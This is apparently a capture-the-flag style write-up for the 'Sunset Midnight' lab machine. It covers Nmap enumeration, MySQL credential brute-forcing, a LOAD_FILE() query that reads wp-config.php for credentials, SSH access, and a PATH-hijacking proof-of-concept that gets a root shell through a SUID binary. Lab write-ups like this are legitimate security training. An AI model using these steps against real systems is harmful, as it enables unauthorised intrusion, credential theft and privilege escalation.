# Sunset Midnight

## Enumerationn

### Nmap scan&#x20;

```
PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 61 OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey: 
|   2048 9f:c5:36:3f:c9:77:a1:40:a2:c7:47:f8:4d:20:0c:33 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCwTXguOKYGouC7JGUC4XMHUvkApYlbf+VKmxODWb7PSMzSsJDDrHB69A+QhyzmW2pmkQOuqyVxvFWWql85jYVUVz4IepZ0Fbhi27KD6RWhgmjr/StblfFiZO242CU/zJLruvGyoVL4vWeOV8gT2IAHUuJdcInt5ZUv+3uQ8e0/T5mrssc4GSb4loyQIz6AEX8b5jEwGrScotathG8Bqi8YeAs1s7wiwGoMC4pYeQp/A/KwWU68+nOwSWDtnc+FLNwS0EJhzoxUW1gB1HPp+RIyZsYSNjN//wYIQLKPdYAN76oZKLDsSGLpY1f0GXCgMOTwA7VIdOPAO4gVC51pXC1R
|   256 d5:07:3f:d3:f8:18:e5:42:5c:75:79:6a:a2:ff:ae:ba (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBPBOOOklArSV6VF3HSM9fT1rS6VvaNtCcvF8Olp5yubkFzizPy4zgw/oRJY4hnPjUDKDN6qlaXzi1wg6yM2HnZE=
|   256 b0:04:1a:46:2c:d8:bd:9b:f6:13:dc:e5:61:9a:ba:44 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAwDq1PNSyhJl7JKUpjrvMjFrBXbO8lPkIucjrSQ7YyY
80/tcp   open  http    syn-ack ttl 61 Apache httpd 2.4.38 ((Debian))
| http-robots.txt: 1 disallowed entry 
|_/wp-admin/
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Did not follow redirect to http://sunset-midnight/
|_http-server-header: Apache/2.4.38 (Debian)
3306/tcp open  mysql   syn-ack ttl 61 MariaDB 5.5.5-10.3.22
| mysql-info: 
|   Protocol: 10
|   Version: 5.5.5-10.3.22-MariaDB-0+deb10u1
|   Thread ID: 15
|   Capabilities flags: 63486
|   Some Capabilities: LongColumnFlag, Support41Auth, Speaks41ProtocolOld, FoundRows, SupportsCompression, SupportsLoadDataLocal, IgnoreSigpipes, ConnectWithDatabase, Speaks41ProtocolNew, SupportsTransactions, InteractiveClient, IgnoreSpaceBeforeParenthesis, DontAllowDatabaseTableColumn, ODBCClient, SupportsMultipleStatments, SupportsAuthPlugins, SupportsMultipleResults
|   Status: Autocommit
|   Salt: B95?~{pA0mVE:/z=]@ge
|_  Auth Plugin Name: mysql_native_password
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
```

### Port 80 - HTTP

Navigating the site redirected to the hostname `sunset-midnight` .I added an entry to my `/etc/hosts` file and able to access the page and the application is running wordpress&#x20;

<figure><img src="../.gitbook/assets/image (711).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (712).png" alt=""><figcaption></figcaption></figure>

Did not find anything useful on the webpage or in wpscan, so moved on to mysql bruteforcing and found valid credentials for user root.

<figure><img src="../.gitbook/assets/image (714).png" alt=""><figcaption></figcaption></figure>

### Port 3306 - Mysql

read local files using `LOAD_FILE()`, exposing `wp-config.php` and recovering valid credentials for the `jose` account.

```
SELECT LOAD_FILE('/var/www/html/wordpress/wp-config.php');
```

<figure><img src="../.gitbook/assets/image (715).png" alt=""><figcaption></figcaption></figure>

### Port 22 - SSH

Authenticated as user jose via SSH using the recovered credentials.

<figure><img src="../.gitbook/assets/image (716).png" alt=""><figcaption></figcaption></figure>

### Privilege Escalation via PATH hijacking

Identified a custom SUID binary (`/usr/bin/status`) that called `system("service ssh status")` without specifying the full path to `service`. Exploited this via PATH hijacking by placing a malicious `service` script earlier in `$PATH`, which executed with root privileges when the binary ran. This granted a root shell via `/bin/bash -p`

<figure><img src="../.gitbook/assets/image (717).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (718).png" alt=""><figcaption></figcaption></figure>

#### PATH hijack PoC

```
cat << 'EOF' > service
#!/bin/bash
/bin/bash -p
EOF

chmod +x service

#Prepend /tmp to PATH so the fake'service' is found first
export PATH=/tmp:$PATH

/usr/bin/status
```

<figure><img src="../.gitbook/assets/image (719).png" alt=""><figcaption></figcaption></figure>
